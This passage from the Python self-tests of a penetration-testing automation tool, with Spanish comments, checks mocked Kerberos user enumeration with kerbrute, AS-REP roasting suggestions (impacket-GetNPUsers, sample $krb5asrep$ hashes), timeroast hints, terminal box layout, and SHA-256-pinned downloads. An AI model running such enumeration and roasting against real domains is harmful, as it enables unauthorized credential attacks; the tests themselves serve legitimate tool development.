    # escritos arriba por fp_kerberos) Y añadir los nuevos, deduplicado case-insensitive
    # (AD: 'Jon' y 'jon' son la MISMA cuenta — no debe duplicar).
    _merge_write_ad_users(_kb_dir, ["Jon", "svc_sql", "backup_user"])
    assert sorted((_kb_dir / "ad_users.txt").read_text().split()) == sorted(
        ["administrator", "jon", "svc_sql", "backup_user"])
    assert any("impacket-GetNPUsers " in n for n in _kbres["next"]), _kbres["next"]
    assert not any("GetNPUsers.py" in n for n in _kbres["next"]), _kbres["next"]
    # Regresión: con dominio conocido + kerbrute encontrando usuarios, el AS-REP roast con
    # '-usersfile ad_users.txt -no-pass' salía DOS VECES en next-steps (una de
    # _kerbrute_userenum, "de los usuarios hallados", y otra fija de fp_kerberos, "1 intento
    # por usuario YA conocido") — visto en vivo, mismo informe real que el de arriba.
    assert sum(f"-usersfile {_ad_users_path(_kb_dir)} -no-pass" in n for n in _kbres["next"]) == 1, _kbres["next"]
    # Regresión #M6: asrep_kerbrute.txt se MEZCLA igual que ad_users.txt, no se pisa — un
    # kerbrute compilado de master (con la detección de AS-REP) encadena varios pases
    # (shortlist/jsmith.txt/awesome-mix) y cada uno puede volcar hashes de cuentas DISTINTAS;
    # antes write_text() a secas dejaba solo los del ÚLTIMO pase, perdiendo los anteriores
    # aunque sus hallazgos siguieran apuntando al mismo fichero.
    (_kb_dir / "asrep_kerbrute.txt").write_text("$krb5asrep$23$alice@DOM:aaa\n")
    _merge_write_asrep_hashes(_kb_dir, ["$krb5asrep$23$bob@DOM:bbb", "$krb5asrep$23$alice@DOM:aaa"])
    assert sorted((_kb_dir / "asrep_kerbrute.txt").read_text().split()) == sorted(
        ["$krb5asrep$23$alice@DOM:aaa", "$krb5asrep$23$bob@DOM:bbb"])   # conserva alice, añade bob, sin duplicar
    # timeroast: sugerencia MANUAL con rango de RIDs acotado (NO el 1-2^31 por defecto del
    # módulo, que puede tardar mucho/ser muy ruidoso) — nunca ejecutado por palantir.
    assert any("-M timeroast" in n and "rids=500-2000" in n for n in _kbres["next"]), _kbres["next"]
    # sin dominio resuelto: NO ejecuta kerbrute, deja la sugerencia con placeholder DOMINIO
    _kb_cmds.clear()
    try:
        _kbres2 = fp_kerberos("10.0.0.1", [{"port": 88, "name": "kerberos-sec", "scripts": {}}],
                              [{"port": 88, "name": "kerberos-sec", "scripts": {}}], {}, False)
    finally:
        globals()["have"] = _real_have_kb3
    assert _kb_cmds == [] and any("DOMINIO" in n for n in _kbres2["next"])

    # P6 (operator-asked, run real): en automático se corren DOS listas curadas (jsmith +
    # awesome-mix). xato-net-10-million-usernames-dup.txt YA NO se lanza sola (~624k, 20-30 min,
    # impracticable y lista equivocada para userenum) — queda como OPT-IN explícito en next[].
    # Mockea _kerbrute_bin/_userenum_wordlist/_awesome_mix_wordlist/run_capture — sin red real.
    _real_kbbin4 = globals()["_kerbrute_bin"]
    _real_wl4 = globals()["_userenum_wordlist"]
    _real_mix4 = globals()["_awesome_mix_wordlist"]
    _real_xato4 = globals()["_xato_dup_wordlist"]
    _real_rc4b = globals()["run_capture"]
    _real_uw4 = globals()["USERENUM_WORDLIST"]

    def _fake_esc_rc_ok(cmd, timeout=None, quiet=False, **kw):
        if _JSMITH_USERLISTS[0] in cmd:
            return 0, "Done! Tested 48705 usernames (0 valid) in 20 seconds"
        if _AWESOME_MIX_USERLISTS[0] in cmd:
            return 0, ("[+] VALID USERNAME:\t svc_sql@corp.local\n"
                       "Done! Tested 25784 usernames (1 valid) in 10 seconds")
        # xato-dup NO debe ejecutarse en automático (P6): si el flujo llegara aquí, las
        # aserciones de abajo (cmd de xato ausente de steps) lo cazarían.
        return 0, ("[+] VALID USERNAME:\t wreed11@corp.local\n"
                   "Done! Tested 624370 usernames (1 valid) in 180 seconds")
    globals()["_kerbrute_bin"] = lambda: "FAKE_KERBRUTE"
    globals()["_userenum_wordlist"] = lambda arg=None: _JSMITH_USERLISTS[0]
    globals()["_awesome_mix_wordlist"] = lambda: _AWESOME_MIX_USERLISTS[0]
    globals()["_xato_dup_wordlist"] = lambda: _XATO_DUP_USERLISTS[0]   # instalada, pero ya no se usa en auto
    globals()["run_capture"] = _fake_esc_rc_ok
    globals()["USERENUM_WORDLIST"] = None
    _esc_dir = Path(tempfile.mkdtemp())
    _esc_res = _fp("kerberos", "Kerberos", [88])
    try:
        _esc_found = _kerbrute_userenum(_esc_res, "10.0.0.5", "corp.local", _esc_dir)
    finally:
        (globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["_awesome_mix_wordlist"],
         globals()["_xato_dup_wordlist"], globals()["run_capture"], globals()["USERENUM_WORDLIST"]) = (
            _real_kbbin4, _real_wl4, _real_mix4, _real_xato4, _real_rc4b, _real_uw4)
    assert _esc_found is True, _esc_res   # awesome-mix encontró svc_sql
    # SOLO 2 pases automáticos (jsmith + awesome-mix); xato-dup NO se ejecuta aunque esté instalada.
    assert sum(_JSMITH_USERLISTS[0] in c for s in _esc_res["steps"] for c in [s["cmd"]]) == 1
    assert sum(_AWESOME_MIX_USERLISTS[0] in c for s in _esc_res["steps"] for c in [s["cmd"]]) == 1
    assert sum(_XATO_DUP_USERLISTS[0] in c for s in _esc_res["steps"] for c in [s["cmd"]]) == 0   # P6: no auto-run
    assert any(s == "info" and "48705 nombre(s) de la lista (jsmith.txt), 0 válido(s)" in t for s, t in _esc_res["findings"]), _esc_res["findings"]
    assert any(s == "media" and "1 usuario(s) AD válidos por kerbrute (awesome-mix-vol1.txt)" in t for s, t in _esc_res["findings"]), _esc_res["findings"]   # F1: enum de usuarios = media, no alta (no es quick-win)
    assert not any("xato-net-10-million" in t for _s, t in _esc_res["findings"]), _esc_res["findings"]   # ningún finding de xato
    # xato-dup se OFRECE como opt-in en next[] (nunca se corre sola).
    assert any(_XATO_DUP_USERLISTS[0] in n and "OPT-IN" in n for n in _esc_res["next"]), _esc_res["next"]
    # ad_users.txt: solo el acierto de awesome-mix (xato no corrió).
    assert sorted((_esc_dir / "ad_users.txt").read_text().split()) == ["svc_sql"]

    # awesome-mix-vol1.txt NI xato-dup instaladas: 1 solo pase (jsmith, 0 usuarios) + sugerencia
    # MANUAL de CADA escalón, SIN segundo/tercer pase de kerbrute — "ningún escalón instalado"
    # no debe lanzar nada, solo dejar las 2 sugerencias.
    _esc_cmds2 = []

    def _fake_esc_rc_noinstall(cmd, timeout=None, quiet=False, **kw):
        _esc_cmds2.append(cmd)
        return 0, "Done! Tested 48705 usernames (0 valid) in 20 seconds"
    globals()["_kerbrute_bin"] = lambda: "FAKE_KERBRUTE"
    globals()["_userenum_wordlist"] = lambda arg=None: _JSMITH_USERLISTS[0]
    globals()["_awesome_mix_wordlist"] = lambda: None
    globals()["_xato_dup_wordlist"] = lambda: None
    globals()["run_capture"] = _fake_esc_rc_noinstall
    globals()["USERENUM_WORDLIST"] = None
    _esc_res2 = _fp("kerberos", "Kerberos", [88])
    try:
        _esc_found2 = _kerbrute_userenum(_esc_res2, "10.0.0.5", "corp.local", None)
    finally:
        (globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["_awesome_mix_wordlist"],
         globals()["_xato_dup_wordlist"], globals()["run_capture"], globals()["USERENUM_WORDLIST"]) = (
            _real_kbbin4, _real_wl4, _real_mix4, _real_xato4, _real_rc4b, _real_uw4)
    assert _esc_found2 is False
    assert len(_esc_cmds2) == 1, _esc_cmds2   # NI segundo NI tercer pase: ninguno está instalado
    assert any("awesome-mix-vol1.txt" in n and "statistically-likely-usernames/master/awesome-mix-vol1.txt" in n
               for n in _esc_res2["next"]), _esc_res2["next"]
    assert any("xato-net-10-million-usernames-dup.txt" in n and "seclists" in n for n in _esc_res2["next"]), _esc_res2["next"]

    # P6: aunque xato-dup esté instalada, NUNCA corre en automático — ni siquiera cuando jsmith y
    # awesome-mix no encuentran a nadie. Solo 2 pases + el opt-in; xato no "rescata" el run.
    _esc_cmds4 = []

    def _fake_esc_rc_chain(cmd, timeout=None, quiet=False, **kw):
        _esc_cmds4.append(cmd)
        return 0, "Done! Tested 10000 usernames (0 valid) in 5 seconds"
    globals()["_kerbrute_bin"] = lambda: "FAKE_KERBRUTE"
    globals()["_userenum_wordlist"] = lambda arg=None: _JSMITH_USERLISTS[0]
    globals()["_awesome_mix_wordlist"] = lambda: _AWESOME_MIX_USERLISTS[0]
    globals()["_xato_dup_wordlist"] = lambda: _XATO_DUP_USERLISTS[0]
    globals()["run_capture"] = _fake_esc_rc_chain
    globals()["USERENUM_WORDLIST"] = None
    _esc_dir4 = Path(tempfile.mkdtemp())
    _esc_res4 = _fp("kerberos", "Kerberos", [88])
    try:
        _esc_found4 = _kerbrute_userenum(_esc_res4, "10.0.0.5", "soupedecode.local", _esc_dir4)
    finally:
        (globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["_awesome_mix_wordlist"],
         globals()["_xato_dup_wordlist"], globals()["run_capture"], globals()["USERENUM_WORDLIST"]) = (
            _real_kbbin4, _real_wl4, _real_mix4, _real_xato4, _real_rc4b, _real_uw4)
    assert _esc_found4 is False, _esc_res4   # nadie encontrado: xato NO corre para "rescatar"
    assert len(_esc_cmds4) == 2, _esc_cmds4   # solo jsmith + awesome-mix
    assert not any(_XATO_DUP_USERLISTS[0] in c for c in _esc_cmds4), _esc_cmds4   # xato nunca se ejecutó
    assert any(_XATO_DUP_USERLISTS[0] in n and "OPT-IN" in n for n in _esc_res4["next"]), _esc_res4["next"]
    assert not (_esc_dir4 / "ad_users.txt").exists() or not (_esc_dir4 / "ad_users.txt").read_text().strip()

    # Un pase PARCIAL (cortado por timeout) NO frena el escalón siguiente: si jsmith se corta,
    # awesome-mix se ejecuta igual (cobertura, no "parar pronto"). xato-dup sigue sin correr (P6).
    _esc_cmds5 = []

    def _fake_esc_rc_partial(cmd, timeout=None, quiet=False, **kw):
        _esc_cmds5.append(cmd)
        if _JSMITH_USERLISTS[0] in cmd:
            return None, "Tested 9000 usernames so far"   # rc=None: run_capture cortó por timeout
        if _AWESOME_MIX_USERLISTS[0] in cmd:
            return 0, ("[+] VALID USERNAME:\t kleo2@corp.local\n"
                       "Done! Tested 25784 usernames (1 valid) in 60 seconds")
        return 0, "Done! Tested 10 usernames (0 valid) in 1 seconds"
    globals()["_kerbrute_bin"] = lambda: "FAKE_KERBRUTE"
    globals()["_userenum_wordlist"] = lambda arg=None: _JSMITH_USERLISTS[0]
    globals()["_awesome_mix_wordlist"] = lambda: _AWESOME_MIX_USERLISTS[0]
    globals()["_xato_dup_wordlist"] = lambda: _XATO_DUP_USERLISTS[0]
    globals()["run_capture"] = _fake_esc_rc_partial
    globals()["USERENUM_WORDLIST"] = None
    _esc_dir5 = Path(tempfile.mkdtemp())
    _esc_res5 = _fp("kerberos", "Kerberos", [88])
    try:
        _esc_found5 = _kerbrute_userenum(_esc_res5, "10.0.0.5", "corp.local", _esc_dir5)
    finally:
        (globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["_awesome_mix_wordlist"],
         globals()["_xato_dup_wordlist"], globals()["run_capture"], globals()["USERENUM_WORDLIST"]) = (
            _real_kbbin4, _real_wl4, _real_mix4, _real_xato4, _real_rc4b, _real_uw4)
    assert len(_esc_cmds5) == 2, _esc_cmds5   # jsmith (parcial) + awesome-mix — el parcial no frenó la cadena
    assert not any(_XATO_DUP_USERLISTS[0] in c for c in _esc_cmds5), _esc_cmds5   # xato no se ejecuta (P6)
    assert _esc_found5 is True, _esc_res5   # awesome-mix encontró kleo2 pese al jsmith parcial
    assert (_esc_dir5 / "ad_users.txt").read_text().strip() == "kleo2"

    # --userenum-wordlist (el operador trajo la suya): NUNCA escala, aunque dé 0 usuarios — ya
    # decidió él qué lista usar.
    _esc_cmds3 = []

    def _fake_esc_rc_own(cmd, timeout=None, quiet=False, **kw):
        _esc_cmds3.append(cmd)
        return 0, "Done! Tested 10 usernames (0 valid) in 1 seconds"
    globals()["_kerbrute_bin"] = lambda: "FAKE_KERBRUTE"
    globals()["_userenum_wordlist"] = lambda arg=None: arg
    globals()["_awesome_mix_wordlist"] = lambda: _AWESOME_MIX_USERLISTS[0]   # SÍ está instalada, pero no debe usarse
    globals()["run_capture"] = _fake_esc_rc_own
    globals()["USERENUM_WORDLIST"] = "/tmp/propia-del-operador.txt"
    _esc_res3 = _fp("kerberos", "Kerberos", [88])
    try:
        _kerbrute_userenum(_esc_res3, "10.0.0.5", "corp.local", None)
    finally:
        (globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["_awesome_mix_wordlist"],
         globals()["run_capture"], globals()["USERENUM_WORDLIST"]) = (_real_kbbin4, _real_wl4, _real_mix4, _real_rc4b, _real_uw4)
    assert len(_esc_cmds3) == 1, _esc_cmds3   # 1 solo pase: --userenum-wordlist nunca escala

    # Cajas: ninguna fila debe descuadrar (ancho visible constante), ni siquiera
    # con una línea larguísima (se trunca) o en cada estilo.
    import contextlib as _cl
    import io as _io
    for _st in ("simple", "double", "grad"):
        _buf = _io.StringIO()
        with _cl.redirect_stdout(_buf):
            box(["corto", "x" * 300], title="RESUMEN · 10.129.0.0", style=_st)
        _ws = {_vis_len(_r) for _r in _buf.getvalue().splitlines()}
        assert len(_ws) == 1, f"box {_st} descuadra: {_ws}"
    # _char_width / _vis_len: un emoji inequívocamente ancho (📄, 'W' en unicodedata) cuenta 2,
    # no 1 — antes len() a secas lo contaba 1 y la fila salía 1 columna más larga de lo
    # calculado ("borde movido" del RESUMEN). Uno de ancho 'ambiguo' (⏱, 'N' pero con
    # Emoji_Presentation=Sí) cuenta 1 — a 2 lo adivinaba bien en una terminal/fuente y mal en
    # otra (un informe real mostró el "borde movido" en sentido CONTRARIO al que el hack
    # original arreglaba), así que ya no se intenta adivinar.
    assert _char_width("a") == 1 and _char_width("📄") == 2 and _char_width("⏱") == 1
    assert _char_width("️") == 0, "el selector de variación no debe sumar columna"
    assert _vis_len("📄x") == 3 and _vis_len("⏱x") == 2
    # La misma caja ('grad', como el RESUMEN) con un emoji ancho en el cuerpo no debe descuadrar
    # ninguna fila frente a las que no lo llevan.
    _bufe = _io.StringIO()
    with _cl.redirect_stdout(_bufe):
        box([f"{C_GREY}Duración:{C_RESET} 1m 2s   ·   1 puerto(s)",
             "Hallazgos: ninguno",
             f"{C_GREY}📄 Informe:{C_RESET} {C_BLUE}/tmp/report.html{C_RESET}"],
            title="RESUMEN · 10.10.10.9", style="grad")
    _ew = {_vis_len(_r) for _r in _bufe.getvalue().splitlines()}
    assert len(_ew) == 1, f"caja 'grad' con emoji ancho descuadra: {_ew}"
    # _box_inner(): la caja NUNCA debe ser más ancha que la terminal REAL — ni siquiera por
    # debajo del antiguo suelo de 40 columnas (un panel de tmux partido, una app SSH de móvil…).
    # Si lo es, la propia terminal envuelve la fila sola y el marco se descuadra, con el mismo
    # síntoma que el bug de los emoji anchos pero por una causa distinta: antes _box_inner()
    # forzaba un suelo de 40 columnas que ganaba incluso a una terminal real más estrecha.
    _real_gts = shutil.get_terminal_size
    try:
        shutil.get_terminal_size = lambda fallback=(100, 24): os.terminal_size((24, 24))
        _bufn = _io.StringIO()
        with _cl.redirect_stdout(_bufn):
            box(["hola"], title="X", style="simple")
        _nrows = _bufn.getvalue().splitlines()
        assert all(_vis_len(_r) <= 24 for _r in _nrows), \
            f"box más ancha que la terminal real (24 cols): {[_vis_len(_r) for _r in _nrows]}"
        assert len({_vis_len(_r) for _r in _nrows}) == 1, "box descuadra en terminal estrecha"
    finally:
        shutil.get_terminal_size = _real_gts
    # wrap=True (quick wins): una línea larguísima se PARTE en varias (no se trunca),
    # el marco sigue cuadrando (ancho constante) y no aparece el … del truncado.
    _bufw = _io.StringIO()
    with _cl.redirect_stdout(_bufw):
        box(["corto", "x" * 300], title="★ QUICK WINS", style="double", wrap=True)
    _rowsw = _bufw.getvalue().splitlines()
    assert len({_vis_len(_r) for _r in _rowsw}) == 1, "box wrap descuadra"
    assert "…" not in _bufw.getvalue(), "wrap no debe truncar con …"
    assert len(_rowsw) > 4, "la línea de 300 debería partirse en varias filas"
    # El contenido entero sobrevive: las 300 'x' repartidas entre las filas suman 300.
    assert sum(_r.count("x") for _r in _rowsw) == 300, "wrap perdió contenido"
    # BUG real (confirmado con un hallazgo real de katana: un comentario HTML capturado con un
    # '\n' + indentación incrustados DENTRO del propio texto del hallazgo, visto en una captura
    # real donde el borde derecho de la caja salía "movido" justo en esa fila): un '\r'/'\n'/'\t'
    # de verdad en una línea rompía el marco — _vis_len/_vis_wrap lo trataban como un carácter
    # normal de ancho 1, pero el terminal SÍ salta de línea ahí al imprimirlo, así que el resto
    # de la fila (relleno + borde de cierre) caía en una fila suelta sin marco.
    _bufnl = _io.StringIO()
    with _cl.redirect_stdout(_bufnl):
        box(["Katana 80: 1 comentario(s) HTML — http://10.129.64.63:80/: Disable file uploads "
             "untill maintenance\n         <button id=\"upload-button\" onclick=\"uploadFile()\">"
             " Upload </button>"],
            title="★ QUICK WINS", style="double", wrap=True)
    _rowsnl = _bufnl.getvalue().splitlines()
    assert len({_vis_len(_r) for _r in _rowsnl}) == 1, f"box con salto de línea incrustado descuadra: {[_vis_len(_r) for _r in _rowsnl]}"
    # _vis_wrap: un carácter ANCHO justo en el punto de corte, sin espacio cerca (corte en
    # seco), no debe dejar la fila en n+1 columnas — antes el desborde se detectaba DESPUÉS de
    # añadir el carácter que se salía, así que esa fila ya lo llevaba dentro.
    _wrows = _vis_wrap("📄" * 10, 9)
    assert all(_vis_len(_r) <= 9 for _r in _wrows), f"_vis_wrap se pasa del presupuesto: {[_vis_len(_r) for _r in _wrows]}"
    assert sum(_r.count("📄") for _r in _wrows) == 10, "_vis_wrap perdió emoji al cortar en seco"
    # Ancho CONSTANTE entre cajas distintas (el fix del "movido"): dos cajas con contenidos de
    # longitud MUY distinta deben salir al MISMO ancho (antes cada una tomaba el de su contenido).
    _wa, _wb = _io.StringIO(), _io.StringIO()
    with _cl.redirect_stdout(_wa):
        box(["x"], title="corta")
    with _cl.redirect_stdout(_wb):
        box(["contenido bastante más largo que el otro, para que se note"], title="otra")
    assert {_vis_len(r) for r in _wa.getvalue().splitlines()} == {_vis_len(r) for r in _wb.getvalue().splitlines()}, "cajas con distinto ancho → se vería 'movido'"
    # phase(): cabecera de fase en caja, cuadra incluso con un título larguísimo (se trunca).
    _wp = _io.StringIO()
    with _cl.redirect_stdout(_wp):
        phase("Fase 9 — " + "z" * 300, "por qué de la fase")
    _pw = {_vis_len(r) for r in _wp.getvalue().splitlines()}
    assert len(_pw) == 1, f"phase descuadra con título largo: {_pw}"
    # phase(): el 'por qué' largo se PARTE en varias líneas en vez de truncarse con … (antes
    # box() sin wrap=True cortaba la explicación a media palabra en casi todas las fases).
    _wp2 = _io.StringIO()
    with _cl.redirect_stdout(_wp2):
        phase("Fase 5d — credenciales aportadas (reutilización entre servicios)",
              "una credencial válida en un servicio suele valer en otros: se prueba cada par "
              "aportado contra SSH/WMI/SMB/RDP/WinRM, con cuidado de no disparar un bloqueo.")
    _phtxt = _wp2.getvalue()
    _phrows = _phtxt.splitlines()
    assert "…" not in _phtxt, f"phase() no debe truncar el 'por qué' con …: {_phtxt}"
    assert len(_phrows) - 2 > 1, f"el 'por qué' largo debería partirse en varias filas: {_phrows}"
    assert len({_vis_len(r) for r in _phrows}) == 1, "phase() wrap descuadra"

    # Banner: orbe (palantír) + wordmark 3D 'palantir' (ANSI Shadow). Se construye en import
    # (si petara, ni llegaríamos aquí); aquí se comprueba que trae ambas partes y que el color
    # del wordmark es degradado con truecolor y cae a cian plano sin él.
    _bare = _ANSI_RE.sub("", BANNER)
    assert "=" in _bare and "█" in _bare, "el banner debe traer el orbe y el wordmark 3D"
    # Versión: semver simple (X.Y.Z) y presente en el pie del banner y, por tanto, disponible
    # para --version y el informe HTML. Fuente única __version__.
    assert re.fullmatch(r"\d+\.\d+\.\d+", __version__), f"__version__ no es semver: {__version__!r}"
    assert f"v{__version__}" in _bare, "el pie del banner debe mostrar la versión"
    _rt = _TRUECOLOR
    try:
        globals()["_TRUECOLOR"] = True
        assert _wm_color("█", 0, 6) != _wm_color("█", 5, 6), "la cara █ debe ir en degradado (fila 0 ≠ fila 5)"
        assert _wm_color("═", 0, 6) and _wm_color(" ", 0, 6) == ""   # arista coloreada; espacio no
        globals()["_TRUECOLOR"] = False
        assert _wm_color("█", 0, 6) == _WORDMARK_COLOR   # sin truecolor: cian plano (fallback)
    finally:
        globals()["_TRUECOLOR"] = _rt
    # _detect_truecolor: un TERM *-256color (Kali por defecto) cuenta como truecolor aunque no
    # haya COLORTERM (el bug que dejaba el wordmark en cian plano); la consola Linux pura no.
    _renv = dict(os.environ)
    _rcr = C_RESET
    try:
        globals()["C_RESET"] = "\033[0m"   # como si hubiera color (tty)
        os.environ.pop("COLORTERM", None); os.environ["TERM"] = "xterm-256color"
        assert _detect_truecolor() is True, "xterm-256color sin COLORTERM debe dar truecolor"
        os.environ["TERM"] = "linux"
        assert _detect_truecolor() is False, "la consola Linux pura NO es truecolor"
        os.environ["COLORTERM"] = "truecolor"
        assert _detect_truecolor() is True
    finally:
        os.environ.clear(); os.environ.update(_renv); globals()["C_RESET"] = _rcr

    # ── Descarga automática de recursos sin apt (jsmith.txt, kerbrute, certipy…) ──
    # _download_file: éxito (escribe el contenido, crea el directorio padre) y fallo (red
    # caída / lo que sea) sin lanzar nunca — se mockea urllib.request.urlopen, no la red real.
    import io as _urio
    import tempfile as _tf
    import urllib.request as _ur
    _real_urlopen = _ur.urlopen

    class _FakeResp(_urio.BytesIO):
        def __enter__(self): return self
        def __exit__(self, *a): self.close()
    _ur.urlopen = lambda req, timeout=None: _FakeResp(b"contenido de prueba")
    try:
        with _tf.TemporaryDirectory() as _td:
            _dest = Path(_td) / "sub" / "fichero.txt"   # subcarpeta que NO existe aún
            _ok, _errmsg = _download_file("https://example.invalid/x", _dest)
            assert _ok and _errmsg is None
            assert _dest.read_bytes() == b"contenido de prueba"
    finally:
        _ur.urlopen = _real_urlopen
    def _boom(req, timeout=None): raise OSError("red caída")
    _ur.urlopen = _boom
    try:
        _ok2, _errmsg2 = _download_file("https://example.invalid/x", "/tmp/no-deberia-escribirse-nunca.txt")
        assert _ok2 is False and "red caída" in _errmsg2
    finally:
        _ur.urlopen = _real_urlopen
    assert not Path("/tmp/no-deberia-escribirse-nunca.txt").exists()   # el fallo no deja basura a medias

    # v2.32.0 — _download_file VERIFICA el SHA-256 y es ATÓMICO. palantir corre con sudo y
    # ejecuta lo que baja, así que un hash distinto (release re-publicada / enlace
    # comprometido) debe descartar la descarga SIN dejar ni el binario ni el '.part'.
    _good_bytes = b"contenido de prueba"
    _good_sha = hashlib.sha256(_good_bytes).hexdigest()
    _ur.urlopen = lambda req, timeout=None: _FakeResp(_good_bytes)
    try:
        with _tf.TemporaryDirectory() as _td:
            _d_ok = Path(_td) / "ok.bin"
            _o, _e = _download_file("https://example.invalid/x", _d_ok, sha256=_good_sha)
            assert _o and _e is None and _d_ok.read_bytes() == _good_bytes
            assert not (Path(_td) / "ok.bin.part").exists()                 # el parcial se renombra, no se queda
            _o, _e = _download_file("https://example.invalid/x", Path(_td) / "up.bin", sha256=_good_sha.upper())
            assert _o, _e                                                    # el hash se compara sin distinguir mayúsculas
            _d_bad = Path(_td) / "bad.bin"
            _o, _e = _download_file("https://example.invalid/x", _d_bad, sha256="0" * 64)
            assert _o is False and "SHA-256 no coincide" in _e and "DESCARTADA" in _e, _e
            assert not _d_bad.exists() and not Path(str(_d_bad) + ".part").exists()   # ni binario ni parcial
            _d_keep = Path(_td) / "ya-instalado.bin"
            _d_keep.write_bytes(b"version anterior buena")
            _o, _e = _download_file("https://example.invalid/x", _d_keep, sha256="f" * 64)
            assert _o is False and _d_keep.read_bytes() == b"version anterior buena"   # un hash malo NO pisa lo que ya hay
    finally:
        _ur.urlopen = _real_urlopen

    # _PINNED_DOWNLOADS: toda descarga ejecutable lleva versión y SHA-256 fijos — nada de
    # 'latest'/'master' (el modo que se eliminó). _pinned_download rechaza lo que no esté fijado.
    assert set(_PINNED_DOWNLOADS) == {"kerbrute", "brutespray", "crt.sh", "linux-exploit-suggester"}
    for _pn, _pp in _PINNED_DOWNLOADS.items():
        assert re.fullmatch(r"[0-9a-f]{64}", _pp["sha256"]), (_pn, _pp["sha256"])
        assert _pp["url"].startswith("https://"), _pn
        assert "/latest/" not in _pp["url"] and "/master/" not in _pp["url"], (_pn, _pp["url"])
        assert _pp["version"], _pn
    _o, _e = _pinned_download("no-fijada", "/tmp/jamas.bin")
    assert _o is False and "no tiene una descarga fijada" in _e
    assert not Path("/tmp/jamas.bin").exists()

    # _install_crtsh: BUG real corregido aquí — el shutil.copy final NO creaba el directorio
    # destino (.local/bin), así que fallaba con 'No such file or directory' si ese directorio
    # todavía no existía (caso normal: operador que nunca usó pipx/pip --user) aunque la
    # descarga/extracción hubieran ido perfectamente. Se construye un .tar.gz REAL en memoria
    # (tarfile, stdlib) con un miembro 'crt.sh' dentro de una subcarpeta con versión — igual
    # que trae la release real (confirmado en el README del repo) — para probar también que
    # se extrae y renombra bien. Nunca toca la red ni GitHub de verdad.
    import tarfile as _tarmod
    _tar_buf = _urio.BytesIO()
    with _tarmod.open(fileobj=_tar_buf, mode="w:gz") as _tar_out:
        _member_data = b"#!/bin/sh\necho fake crt.sh\n"
        _ti = _tarmod.TarInfo(name="crt.sh_3.0.1_linux_amd64/crt.sh")   # subcarpeta, como la release real
        _ti.size = len(_member_data)
        _tar_out.addfile(_ti, _urio.BytesIO(_member_data))
    _tar_bytes = _tar_buf.getvalue()
    _real_idb = globals()["_install_dest_bin"]
    _real_pin_crt = dict(_PINNED_DOWNLOADS["crt.sh"])
    with _tf.TemporaryDirectory() as _cd:
        _cdest = Path(_cd) / "una-carpeta-que-no-existe-todavia" / "crt.sh"
        assert not _cdest.parent.exists()   # el escenario exacto del bug
        globals()["_install_dest_bin"] = lambda name: (_cdest, None)
        _PINNED_DOWNLOADS["crt.sh"]["sha256"] = hashlib.sha256(_tar_bytes).hexdigest()   # el pin real no casa con el tar de juguete
        _ur.urlopen = lambda req, timeout=None: _FakeResp(_tar_bytes)
        try:
            ok_crt, err_crt = _install_crtsh()
            assert ok_crt and err_crt is None, err_crt
            assert _cdest.is_file() and os.access(_cdest, os.X_OK)   # existe Y es ejecutable
            assert _cdest.read_bytes() == _member_data               # contenido correcto, sin corromper
            # v2.32.0: con un tarball que NO casa con el SHA-256 fijado no se instala NADA.
            _cdest.unlink()
            _PINNED_DOWNLOADS["crt.sh"]["sha256"] = "0" * 64
            ok_bad, err_bad = _install_crtsh()
            assert ok_bad is False and "SHA-256 no coincide" in err_bad, err_bad
            assert not _cdest.exists()
        finally:
            _PINNED_DOWNLOADS["crt.sh"].update(_real_pin_crt)
            globals()["_install_dest_bin"] = _real_idb
            _ur.urlopen = _real_urlopen

    # _install_pip_pkg: pipx si está (aísla el entorno); si no, pip3 --user como fallback.
    _real_have_pip, _real_rc_pip = globals()["have"], run_capture
    _pip_cmds = []
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_pip_cmds.append(cmd), (0, "ok"))[1]
    globals()["have"] = lambda name: name == "pipx"
    try:
        ok3, _ = _install_pip_pkg("certipy-ad")
        assert ok3 and _pip_cmds[-1] == ["pipx", "install", "certipy-ad"]
        globals()["have"] = lambda name: False   # sin pipx: cae a pip --user
        ok4, _ = _install_pip_pkg("certipy-ad")
        assert ok4 and _pip_cmds[-1] == [sys.executable, "-m", "pip", "install", "--user", "certipy-ad"]
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_pip, _real_rc_pip

    # _install_jsmith: BUG real corregido aquí — su destino (_JSMITH_USERLISTS[0]) es un
    # path de SISTEMA bajo /usr/share (igual que seclists), a diferencia de kerbrute/
    # certipy/creds/adidnsdump/crt.sh (todos al $HOME del operador, nunca necesitan
    # privilegio): escribir ahí sin sudo daba 'Permission denied' a secas si quien lanza
    # palantir no es root. Ahora: directo si somos root, 'sudo install' si no (mismo
    # patrón que el apt-get install de preflight()). Se mockea urlopen/is_root/run_capture
    # — nunca toca /usr/share real ni invoca sudo de verdad.
    _real_jsmith_urls, _real_isroot, _real_rc_js = tuple(_JSMITH_USERLISTS), is_root, run_capture
    with _tf.TemporaryDirectory() as _jd:
        _jdest = Path(_jd) / "usr-share-sim" / "jsmith.txt"   # simula /usr/share SIN tocarlo
        globals()["_JSMITH_USERLISTS"] = (str(_jdest),) + _real_jsmith_urls[1:]
        _ur.urlopen = lambda req, timeout=None: _FakeResp(b"jsmith\nssmith\n")
        try:
            # rama root: copia DIRECTA, sin pasar por sudo/run_capture en absoluto.
            def _no_rc_expected(*a, **kw):
                raise AssertionError("rama root: NO debería llamar a run_capture/sudo")
            globals()["is_root"] = lambda: True
            globals()["run_capture"] = _no_rc_expected
            ok5, err5 = _install_jsmith()
            assert ok5 and err5 is None
            assert _jdest.read_bytes() == b"jsmith\nssmith\n"
            _jdest.unlink()

            # rama NO root: 'sudo install -D -m 644 <tmp> <dest>' — comando exacto, y el
            # resultado depende tal cual del returncode de sudo (nunca escribe el propio
            # _install_jsmith, lo hace 'install').
            globals()["is_root"] = lambda: False
            _sudo_cmds = []

            def _fake_sudo_rc(cmd, timeout=None, **kw):
                _sudo_cmds.append(cmd)
                return 0, ""
            globals()["run_capture"] = _fake_sudo_rc
            ok6, err6 = _install_jsmith()
            assert ok6 and err6 is None
            assert len(_sudo_cmds) == 1
            _cmd = _sudo_cmds[0]
            assert _cmd[:4] == ["sudo", "install", "-D", "-m"] and _cmd[4] == "644"
            assert _cmd[-1] == str(_jdest)   # el destino es el de verdad, no el temporal

            # rama NO root, 'sudo install' falla: se propaga el fallo, con el motivo.
